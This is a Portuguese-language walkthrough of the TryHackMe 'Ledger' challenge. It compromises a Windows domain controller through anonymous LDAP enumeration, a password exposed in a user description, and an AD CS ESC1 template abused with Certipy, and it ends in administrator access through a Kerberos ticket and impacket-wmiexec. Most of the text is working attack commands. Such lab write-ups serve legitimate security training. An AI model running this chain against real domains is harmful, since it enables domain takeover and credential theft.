# Ledger

Sala: [Ledger](https://tryhackme.com/room/ledger) · Challenge · Hard

O alvo é um controlador de domínio Windows chamado `LABYRINTH`, no domínio `thm.local`. O caminho da sala combina enumeração LDAP sem credenciais, reutilização de uma senha exposta no atributo `description` e uma configuração **ESC1** nos Serviços de Certificados do Active Directory (AD CS). Use a Kali local conectada à VPN e inicie apenas a Lab Machine da sala.

## 1. Reconhecer o domínio e enumerar o LDAP

Substitua `MACHINE_IP` pelo IP apresentado na sala. A varredura identifica DNS, Kerberos, LDAP, SMB e RDP no controlador, além de uma autoridade certificadora no certificado do LDAPS. A página IIS padrão não é o caminho de entrada.

```bash
T=MACHINE_IP
nmap -sC -sV -Pn -p 53,88,135,139,389,445,636,3268,3269,3389 "$T"
ldapsearch -x -H "ldap://$T" -s base -b '' namingContexts
ldapsearch -x -H "ldap://$T" -b 'DC=thm,DC=local' '(objectClass=user)' \
  sAMAccountName description userAccountControl servicePrincipalName > ldap_users.ldif
```

Leia os registros LDAP por blocos, porque `sAMAccountName` e `description` ficam em linhas diferentes. Procure descrições com instrução de troca de senha e anote as contas associadas. Uma delas permite RDP e tem `user.txt` em seu Desktop. Valide a credencial com um login autenticado; listar compartilhamentos por SMB não basta, pois o alvo também aceita uma sessão nula.

```bash
awk 'BEGIN { RS=""; FS="\n" } /Please change it:/ {
  for (i=1; i<=NF; i++) if ($i ~ /^(sAMAccountName|description):/) print $i
  print "---"
}' ldap_users.ldif

# Troque os valores pelas credenciais encontradas no LDAP.
USER='SUSANNA_MCKNIGHT'
PASS='SENHA_DA_DESCRICAO'
xfreerdp /v:"$T" /u:"$USER" /p:"$PASS" /cert:ignore
```

Dentro da sessão RDP, leia `C:\Users\SUSANNA_MCKNIGHT\Desktop\user.txt` e registre a primeira flag.

## 2. Identificar a configuração ESC1

A CA indicada no certificado do LDAPS é `thm-LABYRINTH-CA`. Procure modelos vulneráveis com o Certipy. O modelo `ServerAuth` permite **Client Authentication**, **Enrollee Supplies Subject** e inscrição por usuários autenticados. Essas três propriedades juntas permitem solicitar um certificado com o UPN de outra conta.

```bash
printf '%s %s %s\n' "$T" labyrinth.thm.local thm.local | sudo tee -a /etc/hosts
certipy-ad find -u "${USER}@thm.local" -p "$PASS" -dc-ip "$T" \
  -vulnerable -stdout
```

Se o comando instalado se chamar `certipy`, substitua apenas o nome do binário. Confirme as propriedades de `ServerAuth` na saída antes de solicitar um certificado para o administrador. Use `-target-ip` junto com o FQDN para evitar falhas de resolução; uma falha temporária de RPC pode exigir repetir a solicitação.

```bash
certipy-ad req -u "${USER}@thm.local" -p "$PASS" -dc-ip "$T" \
  -target-ip "$T" -target labyrinth.thm.local \
  -ca thm-LABYRINTH-CA -template ServerAuth \
  -upn administrator@thm.local

certipy-ad auth -pfx administrator.pfx -dc-ip "$T" \
  -username administrator -domain thm.local
```

O `auth` salva um cache Kerberos `administrator.ccache`. A conta de administrador pode rejeitar logon de rede via NTLM mesmo quando o Certipy obtém seu hash; use o ticket Kerberos para acessar o controlador e ler `C:\Users\Administrator\Desktop\root.txt`.

```bash
export KRB5CCNAME="$PWD/administrator.ccache"
impacket-wmiexec -k -no-pass -dc-ip "$T" 'thm.local/administrator@labyrinth.thm.local'
# No prompt remoto:
whoami
powershell -NoProfile -Command "Get-Content 'C:/Users/Administrator/Desktop/root.txt'"
```

Se sua versão do Impacket disponibilizar `wmiexec.py` em vez de `impacket-wmiexec`, use esse nome. Encerre a Lab Machine ao concluir.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is the user flag? | `THM{ENU...}` |
| 1 | 2 | What is the root flag? | `THM{THE...}` |

## Arquivos auxiliares

Os comandos acima usam os arquivos gerados pelas ferramentas durante a análise (`ldap_users.ldif`, o certificado e o cache Kerberos); não há script adicional do repositório para esta sala.
